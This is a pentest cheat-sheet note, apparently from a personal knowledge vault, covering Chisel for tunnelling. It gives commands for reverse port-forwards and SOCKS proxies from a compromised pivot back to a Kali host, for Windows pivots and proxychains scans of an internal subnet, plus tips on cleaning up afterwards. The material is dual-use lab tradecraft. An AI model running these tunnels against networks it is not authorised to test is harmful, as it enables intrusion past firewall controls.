# Chisel — Reverse TCP/SOCKS Tunnel over HTTP/WS
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ PIVOT_HUB]]  ·  [[🔄 00_PIVOT_WORKFLOW]]

> [!TLDR]
> **WHEN:** No SSH on the pivot, TUN/ligolo blocked, or egress is HTTP-only. Chisel tunnels over HTTP/WebSocket and loves **reverse** mode through firewalls.
> **FLOW:** SERVER on Kali (`--reverse`) → CLIENT on pivot connects back → request `R:port` forward or `R:socks`
> **PRIMARY CHECKS:** server listening → client connected ("Connected") → local port/SOCKS appears on Kali
> **GOAL:** Punch a reverse port-forward or SOCKS proxy out of a restrictive network using a single static Go binary.

---

## 🎯 OBJECTIVE
Establish a reverse tunnel so traffic you originate on Kali reaches services the pivot can see, even when the pivot can only make **outbound** connections.

> [!oracle] `R:` means reverse
> In reverse mode the **client** (on the victim) dials **out** to your **server** (Kali). The `R:` forwards are then created *on the server side* — you browse/scan from Kali. This is the firewall-friendly direction.

---

# 🔎 01 — GET THE BINARY
> [!CHECK] Match the target's OS/arch
> Grab prebuilt releases, or build static:
```bash
git clone https://github.com/jpillora/chisel.git && cd chisel
go build -ldflags="-s -w"        # strip symbols → smaller binary
# prebuilt: chisel_<ver>_linux_amd64.gz / _windows_amd64.gz from releases
```

> [!WARNING] Version match
> Server and client should be the **same major version** or the handshake fails silently. Check with `./chisel --version` on both ends.

---

# 💥 02 — REVERSE SINGLE PORT FORWARD

> [!example] Scenario
> Pivot can reach internal web app `192.168.226.129:80`. You want it on Kali's `127.0.0.1:5000`. Pivot can only talk **out** to Kali (`192.168.1.2`).

> [!CHECK] Before you run it
> - Kali server port (8000) reachable by the pivot (outbound allowed). ✅
> - You know the internal `target:port`. ✅

```bash
# Kali (server, reverse enabled)
./chisel server -p 8000 --reverse
```
```bash
# Pivot (client dials back, asks for a reverse forward)
./chisel client 192.168.1.2:8000 R:5000:192.168.226.129:80
```
```bash
# Kali — the internal app is now local
curl http://127.0.0.1:5000
```

---

# 💥 03 — REVERSE SOCKS PROXY  ·  *reach the whole subnet*

> [!example] Scenario
> You want a SOCKS proxy into the internal net, created by the pivot dialing out.

```bash
# Kali
./chisel server -p 8000 --reverse
```
```bash
# Pivot — R:socks opens a SOCKS5 proxy on Kali (default 127.0.0.1:1080)
./chisel client 192.168.1.2:8000 R:socks
```
```bash
# Kali — /etc/proxychains4.conf →  socks5 127.0.0.1 1080
proxychains4 nmap -sT -Pn -n -p 80,445,3389 192.168.226.0/24
```

> [!WARNING] Same SOCKS limits as SSH `-D`
> TCP connect only (`-sT -Pn`), no ICMP, no SYN/UDP through the proxy. If you need those, prefer [[🦎 03_Ligolo-NG]].

---

# 💥 04 — FORWARD MODE (when Kali can reach the pivot)
> [!WHEN] The pivot is directly reachable from Kali (rare in real nets, common in labs)
```bash
# Pivot (server)
./chisel server -p 8000 --socks5
# Kali (client) — forward local 1080 to the pivot's SOCKS
./chisel client 192.168.1.108:8000 1080:socks
```

---

# 🪟 05 — WINDOWS PIVOT
```powershell
# Client on Windows (reverse SOCKS back to Kali)
.\chisel.exe client 192.168.1.2:8000 R:socks
# Reverse single port (RDP of an internal box to Kali:3390)
.\chisel.exe client 192.168.1.2:8000 R:3390:192.168.226.50:3389
```

> [!hubris] ⚖️ OPSEC / stability
> - Add `--keepalive 25s` on the client so idle NAT doesn't drop the tunnel.
> - Chisel over plain HTTP is inspectable; use it knowingly. Clean up the binary when done.

---

## 🔗 Related
- 🦎 Faster / full-stack → [[🦎 03_Ligolo-NG]]  ·  🔐 No-binary → [[🔐 02_SSH_Tunneling]]
- 🧦 Proxy layer & sshuttle → [[🧦 05_Proxychains_Socks_Sshuttle]]  ·  📋 [[📋 06_Port-Forwarding-Cheatsheet]]

> [!INFO] 🗂️ Navigation
> 🏛️ [[🏛️ HOME]] · [[🗂️ PIVOT_HUB]] · [[🔄 00_PIVOT_WORKFLOW]]
